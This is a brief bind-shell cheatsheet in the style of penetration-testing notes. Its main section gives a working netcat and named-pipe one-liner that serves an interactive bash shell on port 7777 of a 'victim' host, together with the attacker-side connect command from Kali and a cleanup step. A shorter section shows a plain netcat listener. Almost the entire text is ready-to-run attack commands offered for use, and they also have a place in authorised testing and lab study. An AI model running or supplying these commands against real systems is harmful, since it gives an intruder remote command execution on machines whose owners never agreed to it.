# Bind Shells — Quick Command Cheatsheet

## 1. Linux Bind Shell (Netcat + Named Pipe `mkfifo`)
Use when Netcat on the target does not support `-e /bin/bash`.

* **Target (Victim — Starts Listener):**
  ```bash
  rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -lvnp 7777 > /tmp/f
  ```

* **Attacker (Kali — Connects to Target):**
  ```bash
  nc -nv <TARGET_IP> 7777
  ```

* **Cleanup on Target:**
  ```bash
  rm -f /tmp/f
  ```

---

## 2. Basic Netcat TCP Listener (Text Only — Not a Shell)
* **Target:** `nc -lvnp 7777`
* **Attacker:** `nc -nv <TARGET_IP> 7777`
